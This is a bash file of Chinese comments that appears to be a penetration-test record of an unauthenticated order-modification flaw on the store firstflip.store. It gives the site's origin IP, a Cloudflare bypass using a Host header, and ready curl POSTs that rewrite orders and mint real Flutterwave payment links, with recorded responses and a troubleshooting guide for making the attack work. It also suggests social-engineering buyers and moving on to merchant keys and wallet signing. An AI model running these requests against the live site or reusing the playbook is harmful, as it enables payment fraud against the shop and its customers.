#!/usr/bin/env bash
# ============================================================================
# firstflip.store 订单子路由 requote / pay-ngn 完全无鉴权
#   —— 匿名 POST 持久改写任意订单 paymentMethod / amountNgn / rateLockExpiresAt，
#      并生成归属该订单的真实 Flutterwave 托管收款链接
#
# 归类：unauthorized（IDOR / BOLA — 只按 reference 绑对象，不校验会话与归属）
# 严重度：high
# 实测：task#231 / finding_id=3139，verdict=verified / status=confirmed
#
# 与 kb#28537 的关系：同域同订单域的另一维度。kb#28537 是 GET 单订单读取（读方向，
#   X-Review-Token 形同虚设）；本条是 POST requote / pay-ngn（写方向）。
#   读条目的正控/负控（reference 末位改 1 位 → 404；GET /api/store/orders 列表 → 401）
#   在本条同样适用，两条互补，不重复。
# ============================================================================
#
# ---------------------------------------------------------------------------
# 【0】指纹与前提
# ---------------------------------------------------------------------------
#   商城子站 firstflip.store（Next.js 风格 SPA + 自研 JSON API /api/store/*）
#   同后端 vhost：api.firstflip.ng（两条 vhost 实测结论一致）
#   源站：46.224.229.94:443（Server: nginx/1.24.0 (Ubuntu)），前置 Cloudflare
#   reference 形态：STORE-<年>-<8 位 A-Z0-9>，空间约 36^8
#   前置：零账号 / 零 Cookie / 零 Authorization / 零 form-token / 零 reviewToken
#         只需一个已存在的 reference（可匿名自建：GET /api/store/form-token
#         → sleep ≥3s → POST /api/store/orders，见 kb#28537 步骤 1-2）
#
#   信道（本条最容易踩的坑）：
#     本机直连 46.224.229.94:443 超时（curl(28)）；域名直连 /api/* 被 Cloudflare 403。
#     可用姿势：URL 写 IP + Host 头，或 --resolve 钉源站。
#
# ---------------------------------------------------------------------------
# 【1】基线：确认 reference 是真实有效订单，记下当前支付方式/金额/锁定期
# ---------------------------------------------------------------------------
#   curl -sS -k -H "Host: firstflip.store" https://46.224.229.94/api/store/orders/<REFERENCE>
#
#   实测（STORE-2026-BMCWQD5J，200/1027B）：
#     status=pending_payment
#     paymentMethod=ngn_flutterwave
#     amountNgn=35695
#     cryptoAmount=24.17112832
#     rateLockExpiresAt=2026-11-12T15:24:03.248Z
#     paidAt=null
#
# ---------------------------------------------------------------------------
# 【2】主判据：匿名空体 POST requote —— 重算报价并回吐收款地址
# ---------------------------------------------------------------------------
#   curl -sS -k -X POST -H "Host: firstflip.store" \
#        https://46.224.229.94/api/store/orders/<REFERENCE>/requote
#   # 空 body、无 Content-Type、无 Cookie、无 Authorization、无任何 token
#
#   实测 200/371B：
#     {"status":"success","data":{
#        "reference":"STORE-2026-BMCWQD5J","totalUsd":25,
#        "cryptoCurrency":"USDT","cryptoAmount":24.11266527,
#        "ngnEquivalent":33995,
#        "rateLockExpiresAt":"2026-11-12T17:43:51.927Z",
#        "paymentAddress":"TUxm2MVHKPpXdDbk3DqzAr7fR3De2FW2ut",
#        "paymentNetwork":"trcontrol channel0","paymentMethod":"crypto"}}
#
#   ★ paymentAddress 是站方 USDT-TRC20 收款/归集地址（与建单时下发一致），
#     说明 requote 走真实报价/收款路由，不是模板回显。
#
# ---------------------------------------------------------------------------
# 【3】回读证明写已持久化（不是一次性响应）
# ---------------------------------------------------------------------------
#   curl -sS -k -H "Host: firstflip.store" https://46.224.229.94/api/store/orders/<REFERENCE>
#
#   实测 200/1017B：
#     paymentMethod : ngn_flutterwave  → crypto        （被改）
#     amountNgn     : 35695            → null          （被清空）
#     rateLockExpiresAt : 15:24:03Z    → 17:43:51Z     （延后约 2.3 小时）
#     status        : pending_payment  （未变）
#     paidAt        : null             （未变）
#
#   判据：POST 响应字段与随后 GET 回读字段一致 ⇒ 落库，非内存态。
#
# ---------------------------------------------------------------------------
# 【4】匿名生成归属该订单的真实 Flutterwave 托管收款链接
# ---------------------------------------------------------------------------
#   curl -sS -k -X POST -H "Host: firstflip.store" \
#        https://46.224.229.94/api/store/orders/<REFERENCE>/pay-ngn
#   # 同样空 body、零凭据
#
#   实测 200/220B：
#     {"status":"success","data":{
#        "link":"https://checkout.flutterwave.com/v3/hosted/pay/flwlnk-01m78c0ww26hw5t0f9vn9kszbe",
#        "amountNgn":35695,"usdTotal":25,"usdNgnRate":1359.8,
#        "feePercent":5,"reference":"STORE-2026-BMCWQD5J"}}
#
#   判据：link 主机是 checkout.flutterwave.com + 路径前缀 /v3/hosted/pay/flwlnk-*，
#         且同一响应回带该订单 reference / amountNgn / usdTotal ⇒ 真实收单会话，
#         非前端拼接伪链接。随后 GET 回读 paymentMethod 已变回 ngn_flutterwave。
#
#   ★ 两次写互相覆盖：requote 把单切到 crypto（amountNgn=null），pay-ngn 又切回
#     ngn_flutterwave（amountNgn=35695）。同一订单支付口径可被任意匿名方反复翻转。
#
# ---------------------------------------------------------------------------
# 【5】客户端 body 不可驱动（影响面必须精确界定，别过度声称）
# ---------------------------------------------------------------------------
#   curl -sS -k -X POST -H "Host: firstflip.store" -H 'Content-Type: application/json' \
#        https://46.224.229.94/api/store/orders/<REFERENCE>/requote \
#        -d '{"totalUsd":1,"cryptoAmount":0.01,"status":"paid",
#             "paidAt":"2026-01-01T00:00:00Z","paymentAddress":"ATTACKER_WALLET"}'
#
#   实测：200，但 totalUsd 仍为服务端重算值、paymentAddress 仍是 TUxm2MVHK…、
#         status 仍 pending_payment、paidAt 仍 null。
#   ⇒ 服务端白名单过滤 body 并全量重算，金额/状态/收款地址不可注入。
#   ⇒ 本条危害域 = 「支付方式 + 报价 + 报价锁定期 + 收款链接」，不含 status 跃迁。
#
# ---------------------------------------------------------------------------
# 【6】方法差分对照（最有复用价值的判据，也最容易误判）
# ---------------------------------------------------------------------------
#   GET  https://46.224.229.94/api/store/orders/<REFERENCE>/requote
#   → 401/47B {"success":false,"message":"Token is required"}
#
#   POST https://46.224.229.94/api/store/zzz-totally-bogus-nonexistent
#   → 401/47B 同上，逐字节同构
#
#   ⇒ 47B「Token is required」是全局兜底，**不能**作为"路由存在/不存在"的证据。
#   ⇒ 鉴权缺口的分界是 HTTP 方法（POST 未挂鉴权），不是 vhost、不是路径。
#   ⇒ 只发 GET 看到 401 就收手，会漏掉整条链。
#
#   阳性对照（证明该 vhost 确有匿名可达真实业务路由）：
#     GET  /api/store/rates          → 200/173B {"USD_TO_NGN":1359.8,"ngnFeePercent":5}
#     POST /api/store/track/seen  {} → 400/50B {"message":"Unknown tag or event"}
#
# ---------------------------------------------------------------------------
# 【7】判据速记表
# ---------------------------------------------------------------------------
#   | 请求                                     | 期望                                                   | 含义                 |
#   |------------------------------------------|--------------------------------------------------------|----------------------|
#   | GET  /orders/{ref}                       | 200 + paymentMethod/amountNgn/rateLockExpiresAt        | 基线，记录三字段     |
#   | POST /orders/{ref}/requote（空体零凭据） | 200 success + paymentAddress + paymentNetwork          | 主判据               |
#   | GET  /orders/{ref} 回读                   | paymentMethod=crypto、amountNgn=null、锁定期延后        | 写已落库             |
#   | POST /orders/{ref}/pay-ngn（空体零凭据） | 200 + checkout.flutterwave.com/v3/hosted/pay/flwlnk-*  | 匿名造真实收款链接   |
#   | GET  /orders/{ref}/requote               | 401/47B（与伪路径 POST 同构）                          | 全局兜底，非路由证据 |
#   | POST /orders/<伪 reference>/requote      | 404 / 非 200                                           | 负控：按 ref 真查库  |
#
# ---------------------------------------------------------------------------
# 【8】失败时的常见原因（按顺序排查）
# ---------------------------------------------------------------------------
#   直连超时 curl(28) / 403 Cloudflare 页面
#       → 别打域名。URL 写 https://46.224.229.94 + -H "Host: firstflip.store"，
#         或 --resolve firstflip.store:443:46.224.229.94。响应头应见
#         Server: nginx/1.24.0 (Ubuntu) 且无 cf-ray，才算打到源站。
#   走平台 mitm 代理后响应被改写 / 拿不到 200
#       → 本条经代理以 IP+Host 形式可通；对照 Server 头与响应字节数
#         （1027 / 371 / 220 / 173）即可判断是否被改写。
#   401 + 47B
#       → 大概率方法错（GET 打 requote）或路径拼错（少 /api/store 前缀）。
#         换 POST 重试；不要把 47B 当成"目标已修复"。
#   404 Order not found
#       → reference 打错（对大小写/尾位敏感，末位改 1 位即 404），或已被清理。
#         先匿名自建一笔探针单拿新 reference。
#   200 但 paymentMethod 没变
#       → 订单已 paid / cancelled / 过期，状态机不再接受 requote；
#         换一笔 pending_payment 的自建单复测。
#   200 但 data.link 不是 checkout.flutterwave.com
#       → 收单渠道换了（Paystack/OPay/PalmPay）或 pay-ngn 路由被改；
#         从前端 bundle 重新提 /api/store/* 路径清单。
#
# ---------------------------------------------------------------------------
# 【9】影响边界（如实，勿夸大）
# ---------------------------------------------------------------------------
#   已坐实：
#     - 任意匿名者仅凭 reference 即可对该订单执行 requote / pay-ngn
#     - 持久改写 paymentMethod、amountNgn、rateLockExpiresAt（可反复来回翻转）
#     - 可延长报价锁定期（本例 +2.3h）：汇率波动方向有利时构成"锁定旧价"机制面
#       （本条未做汇率套利验证，仅指出机制）
#     - 可为任意订单生成真实 Flutterwave 托管收款链接（可配合社工"请用新链接重付"
#       造成对账混乱/订单纠纷；款项仍进站方，本条未验证资金截留）
#   未坐实（明确未越界）：
#     - 未实现 status → paid 跃迁（全程 pending_payment、paidAt=null）
#     - 未支付、未提现、未改收款地址（服务端 body 白名单过滤）
#     - 只操作自有两笔单（STORE-2026-YMDA6W8Y / STORE-2026-BMCWQD5J），
#       约 55 发、≤2 req/s，未触碰他人订单
#   下一步可延展（需另行授权）：
#     - 结合订单库中 rateLockExpiresAt + amountNgn 的组合量化锁汇套利
#     - 横向到商户密钥（epay key / cronkey）与热钱包签名服务
#
# ---------------------------------------------------------------------------
# 【10】原始证据落盘（本次任务）
# ---------------------------------------------------------------------------
#   /root/artex/data/tasks/231/i115716/{p1.json,p2.json,p3.json,p5.json,
#                                       matrix_store.tsv,matrix_api.tsv}
#   两 vhost（firstflip.store / api.firstflip.ng）× 两笔自有单交叉复测结果一致。
# ============================================================================